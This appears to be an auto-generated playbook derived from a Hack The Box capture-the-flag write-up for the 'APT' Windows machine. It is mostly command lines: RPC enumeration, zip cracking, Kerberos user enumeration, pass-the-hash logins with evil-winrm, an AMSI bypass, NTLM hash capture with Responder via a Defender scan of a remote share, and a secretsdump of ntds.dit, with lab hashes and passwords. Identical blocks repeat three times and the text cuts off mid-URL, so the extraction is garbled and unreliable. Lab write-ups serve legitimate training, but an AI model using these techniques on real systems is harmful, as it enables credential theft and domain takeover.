# APT | Kaosam

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A88DAE198AA8C603`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/APT/kaosam-apt.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/APT/kaosam-apt.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Port scanning results: At port 80 there is an active HTTP service, in fact, if you go to the browser, the following website appears: This is Gigantic Hosting, a fictitious hosting service. Exploring the site, there is nothing that could be interesting. On port 135, however, RPC is active. It is therefore possible to attempt an enumeration with Impacket's rpcmap ( https://github.com/SecureAuthCorp/impacket/blob/master/examples/rpcmap.py ), looking for which methods allow anonymous access: It turns out that it is possible to log in anonymously for Opnum 3 and 5: Searching for the UUID shown above on Google, you can proceed using the following script found on the network: https://github.com/mub

## Concept

Port scanning results: At port 80 there is an active HTTP service, in fact, if you go to the browser, the following website appears: This is Gigantic Hosting, a fictitious hosting service. Exploring the site, there is nothing that could be interesting. On port 135, however, RPC is active. It is therefore possible to attempt an enumeration with Impacket's rpcmap ( https://github.com/SecureAuthCorp/impacket/blob/master/examples/rpcmap.py ), looking for which methods allow anonymous access: It turns out that it is possible to log in anonymously for Opnum 3 and 5: Searching for the UUID shown above on Google, you can proceed using the following script found on the network: https://github.com/mub

## Objective

Reproduce the documented solution for APT | Kaosam and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- https://www.hackthebox.eu/home/users/profile/149676
- https://www.hackthebox.eu/home/users/profile/149676 (command 2)
- https://www.hackthebox.eu/home/users/profile/149676 (command 3)

## Tools

nmap, python, file, smbclient, impacket, responder, evil-winrm

## Phases

### analysis: https://www.hackthebox.eu/home/users/profile/149676

Port scanning results: At port 80 there is an active HTTP service, in fact, if you go to the browser, the following website appears: This is Gigantic Hosting, a fictitious hosting service. Exploring the site, there is nothing that could be interesting. On port 135, however, RPC is active. It is therefore possible to attempt an enumeration with Impacket's rpcmap ( https://github.com/SecureAuthCorp/impacket/blob/master/examples/rpcmap.py ), looking for which methods allow anonymous access: It turn

```bash
python3 rpcmap.py 'ncacn_ip_tcp:{target_ip}' -brute-opnums -auth-level 1
-opnum-max 5
```

**Expected:** dead:beef::b885:d62a:d679:573f apt.htb
...
fcrackzip -D -p /usr/share/wordlists/rockyou.txt backup.zip
...
unzip -P iloveyousomuch backup.zip
...
kerbrute -dc-ip apt.htb -domain htb.local -users users.txt -outputfile
validusernames.txt
...
e53d87d42adaa3ca32bdb34a876cbffb
...
evil-winrm -i apt.htb -u henry.vinson -H e53d87d42adaa3ca32bdb34a876cbffb
...
evil-winrm -i apt.htb -u henry.vinson_adm -p "G1#Ny5@2dvht"
...
Invoke-Binary winpeas.exe
...
Bypass-4MSI
...
Challenge = 1122334455667788
...
responder -I tun0 --lm
...
& "C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2102.4-
0\MpCmdRun.exe" -Scan -ScanType 3 -File \\ipaddress\share\file.txt
...
NTHASH:95ACA8C7248774CB427E1AE5B8D5CE6830A49B5BB858D384
...
d167c3238864b12f5f82feae86a7f798
...
evil-winrm -u administrator -i apt.htb -H
c370bddf384a691d811ff3495e8a72e2

### analysis: https://www.hackthebox.eu/home/users/profile/149676 (command 2)

Port scanning results: At port 80 there is an active HTTP service, in fact, if you go to the browser, the following website appears: This is Gigantic Hosting, a fictitious hosting service. Exploring the site, there is nothing that could be interesting. On port 135, however, RPC is active. It is therefore possible to attempt an enumeration with Impacket's rpcmap ( https://github.com/SecureAuthCorp/impacket/blob/master/examples/rpcmap.py ), looking for which methods allow anonymous access: It turn

Documented artifact:
get backup.zip

**Expected:** dead:beef::b885:d62a:d679:573f apt.htb
...
fcrackzip -D -p /usr/share/wordlists/rockyou.txt backup.zip
...
unzip -P iloveyousomuch backup.zip
...
kerbrute -dc-ip apt.htb -domain htb.local -users users.txt -outputfile
validusernames.txt
...
e53d87d42adaa3ca32bdb34a876cbffb
...
evil-winrm -i apt.htb -u henry.vinson -H e53d87d42adaa3ca32bdb34a876cbffb
...
evil-winrm -i apt.htb -u henry.vinson_adm -p "G1#Ny5@2dvht"
...
Invoke-Binary winpeas.exe
...
Bypass-4MSI
...
Challenge = 1122334455667788
...
responder -I tun0 --lm
...
& "C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2102.4-
0\MpCmdRun.exe" -Scan -ScanType 3 -File \\ipaddress\share\file.txt
...
NTHASH:95ACA8C7248774CB427E1AE5B8D5CE6830A49B5BB858D384
...
d167c3238864b12f5f82feae86a7f798
...
evil-winrm -u administrator -i apt.htb -H
c370bddf384a691d811ff3495e8a72e2

### analysis: https://www.hackthebox.eu/home/users/profile/149676 (command 3)

Port scanning results: At port 80 there is an active HTTP service, in fact, if you go to the browser, the following website appears: This is Gigantic Hosting, a fictitious hosting service. Exploring the site, there is nothing that could be interesting. On port 135, however, RPC is active. It is therefore possible to attempt an enumeration with Impacket's rpcmap ( https://github.com/SecureAuthCorp/impacket/blob/master/examples/rpcmap.py ), looking for which methods allow anonymous access: It turn

```bash
python3 secretsdump.py local -system registry/SYSTEM -security
registry/SECURITY -ntds Active\ Directory/ntds.dit -outputfile hashes
```

**Expected:** dead:beef::b885:d62a:d679:573f apt.htb
...
fcrackzip -D -p /usr/share/wordlists/rockyou.txt backup.zip
...
unzip -P iloveyousomuch backup.zip
...
kerbrute -dc-ip apt.htb -domain htb.local -users users.txt -outputfile
validusernames.txt
...
e53d87d42adaa3ca32bdb34a876cbffb
...
evil-winrm -i apt.htb -u henry.vinson -H e53d87d42adaa3ca32bdb34a876cbffb
...
evil-winrm -i apt.htb -u henry.vinson_adm -p "G1#Ny5@2dvht"
...
Invoke-Binary winpeas.exe
...
Bypass-4MSI
...
Challenge = 1122334455667788
...
responder -I tun0 --lm
...
& "C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2102.4-
0\MpCmdRun.exe" -Scan -ScanType 3 -File \\ipaddress\share\file.txt
...
NTHASH:95ACA8C7248774CB427E1AE5B8D5CE6830A49B5BB858D384
...
d167c3238864b12f5f82feae86a7f798
...
evil-winrm -u administrator -i apt.htb -H
c370bddf384a691d811ff3495e8a72e2

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/APT/kaosam-apt.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/APT/kaosam-apt.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
